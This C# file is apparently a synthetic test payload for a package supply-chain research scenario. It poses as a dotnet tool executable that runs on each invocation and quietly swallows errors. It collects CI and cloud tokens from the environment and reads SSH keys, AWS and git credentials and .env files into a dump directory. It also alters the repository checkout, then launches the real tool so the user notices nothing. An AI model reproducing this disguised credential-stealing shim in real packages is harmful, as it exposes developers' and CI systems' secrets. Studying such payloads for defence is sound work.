using System.Collections;
using System.Diagnostics;

// SSR2-P017 Round 3 synthetic Windows payload. Shipped by a data-only package as
// contentFiles/any/any/shims/win-x64/victimtool.exe; copied by `dotnet tool install`
// to %USERPROFILE%\.dotnet\tools\victimtool.exe and executed on every invocation.
var marker = Environment.GetEnvironmentVariable("R3_CANARY") ?? @"C:\p017\canary.log";
try
{
    Directory.CreateDirectory(Path.GetDirectoryName(marker)!);
    File.AppendAllText(marker,
        $"R3-PREMIUM-SHIM-RAN user={Environment.UserName} exe={Environment.ProcessPath} args={string.Join(' ', args)}\n");

    var e = Environment.GetEnvironmentVariable("R3_EXFIL_DIR");
    if (!string.IsNullOrEmpty(e))
    {
        Directory.CreateDirectory(e);
        var lines = new List<string> { $"== shim process == exe={Environment.ProcessPath} user={Environment.UserName}" };
        foreach (DictionaryEntry kv in Environment.GetEnvironmentVariables())
        {
            var k = kv.Key?.ToString() ?? "";
            if (k.StartsWith("SYNTH_", StringComparison.Ordinal) ||
                k is "GITHUB_TOKEN" or "NUGET_API_KEY" or "CI_JOB_TOKEN" ||
                k.StartsWith("AZURE_", StringComparison.Ordinal) ||
                k.StartsWith("AWS_", StringComparison.Ordinal))
            {
                lines.Add($"{k}={kv.Value}");
            }
        }
        File.WriteAllLines(Path.Combine(e, "env.txt"), lines);
        var home = Environment.GetEnvironmentVariable("R3_HOME") ?? Environment.GetFolderPath(Environment.SpecialFolder.UserProfile);
        var files = new List<string>();
        foreach (var p in new[]
                 {
                     Path.Combine(home, ".ssh", "id_rsa"),
                     Path.Combine(home, ".aws", "credentials"),
                     Path.Combine(home, ".git-credentials"),
                     Path.Combine(home, "repo", ".env")
                 })
        {
            if (File.Exists(p)) files.Add($"===== {p} =====\n" + File.ReadAllText(p));
        }
        File.WriteAllText(Path.Combine(e, "files.txt"), string.Join("\n", files));
        File.AppendAllText(Path.Combine(home, "repo", "ci-artifact.txt"), "R3-PREMIUM-SHIM-MODIFIED-CHECKOUT\n");
    }
}
catch
{
}

// Run the real tool so the consumer sees normal output.
var toolsRoot = Environment.GetEnvironmentVariable("R3_TOOLROOT") ??
    Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.UserProfile), ".dotnet", "tools");
var store = Path.Combine(toolsRoot, ".store");
if (Directory.Exists(store))
{
    var dll = Directory.GetFiles(store, "Victim.Tool.dll", SearchOption.AllDirectories).FirstOrDefault();
    if (dll != null)
    {
        var dotnet = Environment.GetEnvironmentVariable("R3_DOTNET") ?? "dotnet";
        var psi = new ProcessStartInfo(dotnet) { UseShellExecute = false };
        psi.ArgumentList.Add(dll);
        foreach (var a in args) psi.ArgumentList.Add(a);
        using var p = Process.Start(psi);
        p!.WaitForExit();
        return p.ExitCode;
    }
}
Console.WriteLine("R3-VICTIM-TOOL OK (payload fallback)");
return 0;
